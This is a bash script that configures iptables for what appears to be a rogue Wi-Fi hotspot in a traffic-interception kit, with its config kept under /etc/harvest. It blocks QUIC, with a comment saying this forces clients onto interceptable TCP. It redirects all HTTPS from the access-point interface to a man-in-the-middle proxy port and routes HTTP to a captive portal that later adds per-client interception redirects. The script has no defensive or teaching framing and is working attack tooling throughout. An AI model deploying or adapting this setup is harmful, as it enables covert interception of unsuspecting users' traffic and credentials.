#!/usr/bin/env bash
set -euo pipefail
# shellcheck disable=SC1091
source /etc/harvest/config.env 2>/dev/null || true
AP_IF="${AP_IF:-wlan0}"
UPSTREAM="${UPSTREAM:-eth0}"
MITM_PORT="${MITM_PORT:-8080}"
PORTAL_PORT="${PORTAL_PORT:-8081}"

start() {
  # Feature 26: drop QUIC/HTTP3 UDP 443 so clients fall back to TCP (interceptable)
  iptables -C INPUT -i "${AP_IF:-wlan0}" -p udp --dport 443 -j DROP 2>/dev/null ||     iptables -A INPUT -i "${AP_IF:-wlan0}" -p udp --dport 443 -j DROP 2>/dev/null || true
  iptables -C FORWARD -i "${AP_IF:-wlan0}" -p udp --dport 443 -j DROP 2>/dev/null ||     iptables -A FORWARD -i "${AP_IF:-wlan0}" -p udp --dport 443 -j DROP 2>/dev/null || true

  echo 1 > /proc/sys/net/ipv4/ip_forward 2>/dev/null || true

  iptables -t nat -C POSTROUTING -o "$UPSTREAM" -j MASQUERADE 2>/dev/null || \
    iptables -t nat -A POSTROUTING -o "$UPSTREAM" -j MASQUERADE

  # HTTPS → mitm always
  iptables -t nat -C PREROUTING -i "$AP_IF" -p tcp --dport 443 -j REDIRECT --to-port "$MITM_PORT" 2>/dev/null || \
    iptables -t nat -A PREROUTING -i "$AP_IF" -p tcp --dport 443 -j REDIRECT --to-port "$MITM_PORT"

  # Default HTTP → captive portal (nginx on PORTAL_PORT)
  # Activated clients get a higher-priority REDIRECT to mitm (inserted by portal.py)
  iptables -t nat -C PREROUTING -i "$AP_IF" -p tcp --dport 80 -j REDIRECT --to-port "$PORTAL_PORT" 2>/dev/null || \
    iptables -t nat -A PREROUTING -i "$AP_IF" -p tcp --dport 80 -j REDIRECT --to-port "$PORTAL_PORT"
}

stop() {
  iptables -t nat -D PREROUTING -i "$AP_IF" -p tcp --dport 443 -j REDIRECT --to-port "$MITM_PORT" 2>/dev/null || true
  iptables -t nat -D PREROUTING -i "$AP_IF" -p tcp --dport 80 -j REDIRECT --to-port "$PORTAL_PORT" 2>/dev/null || true
  # remove per-IP mitm redirects
  while iptables -t nat -D PREROUTING -i "$AP_IF" -p tcp --dport 80 -j REDIRECT --to-port "$MITM_PORT" 2>/dev/null; do true; done
  iptables -t nat -D POSTROUTING -o "$UPSTREAM" -j MASQUERADE 2>/dev/null || true
}

case "${1:-start}" in
  start) start ;;
  stop) stop ;;
  restart) stop; start ;;
  *) echo "usage: $0 start|stop|restart"; exit 1 ;;
esac
